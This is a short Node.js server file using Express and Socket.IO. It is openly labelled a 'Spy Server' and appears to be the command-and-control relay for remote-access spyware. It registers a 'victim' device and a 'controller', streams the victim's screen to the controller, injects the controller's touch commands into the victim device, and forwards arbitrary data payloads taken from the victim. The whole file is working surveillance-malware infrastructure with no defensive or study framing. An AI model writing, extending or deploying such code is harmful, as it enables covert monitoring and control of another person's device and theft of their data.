// server.js

const express = require('express');
const http = require('http');
const { Server } = require("socket.io");
const cors = require('cors');

const app = express();
app.use(cors());

// Health check endpoint for Render
app.get('/health', (req, res) => {
    res.status(200).send('OK');
});

const server = http.createServer(app);
const io = new Server(server, {
  cors: {
    origin: "*", // Allow any client to connect
    methods: ["GET", "POST"]
  }
});

// Store connected devices
let victimSocketId = null;
let controllerSocketId = null;

io.on('connection', (socket) => {
  console.log(`User connected: ${socket.id}`);

  socket.on('register_victim', () => {
    victimSocketId = socket.id;
    console.log(`Victim registered: ${victimSocketId}`);
    socket.emit('connected_as', 'victim');
  });

  socket.on('register_controller', () => {
    controllerSocketId = socket.id;
    console.log(`Controller registered: ${controllerSocketId}`);
    socket.emit('connected_as', 'controller');
    
    if(victimSocketId) {
        io.to(victimSocketId).emit('controller_ready');
    }
  });

  socket.on('screen_data', (data) => {
    if (controllerSocketId) {
      io.to(controllerSocketId).emit('update_screen', data);
    }
  });

  socket.on('touch_command', (coords) => {
    if (victimSocketId) {
      io.to(victimSocketId).emit('inject_touch', coords);
    }
  });

  socket.on('send_data', (payload) => {
    if (controllerSocketId) {
      io.to(controllerSocketId).emit('receive_data', payload);
    }
  });

  socket.on('disconnect', () => {
    console.log('User disconnected');
    if (socket.id === victimSocketId) victimSocketId = null;
    if (socket.id === controllerSocketId) controllerSocketId = null;
  });
});

// START SERVER ON RENDER PORT
const PORT = process.env.PORT || 8080;
server.listen(PORT, () => {
  console.log(`Spy Server running on port ${PORT}`);
});
